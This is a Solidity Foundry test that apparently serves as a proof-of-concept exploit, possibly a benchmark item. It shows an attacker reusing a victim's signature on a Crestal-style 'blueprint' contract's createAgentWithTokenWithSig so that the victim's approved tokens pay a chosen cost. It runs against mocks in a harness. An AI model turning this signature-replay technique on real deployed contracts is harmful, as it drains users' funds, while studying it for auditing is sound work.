// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L05_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant FUND = 1000e18;
    uint256 private constant PK = 0xA11CE;

    bytes32 private constant PROJECT_ID = bytes32(uint256(0x1234));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayment();
        _fundAndApprove(victim);

        bytes memory sig = _sign();
        uint256 beforeVictim = mockToken.balanceOf(victim);
        uint256 beforeFee = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, attacker, SERVER, address(mockToken), sig
        );

        uint256 afterVictim = mockToken.balanceOf(victim);
        uint256 afterFee = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        assertEq(beforeVictim - afterVictim, COST, "victim did not pay attacker-chosen cost");
        assertEq(afterFee - beforeFee, COST, "fee wallet did not receive victim funds");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, FUND);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
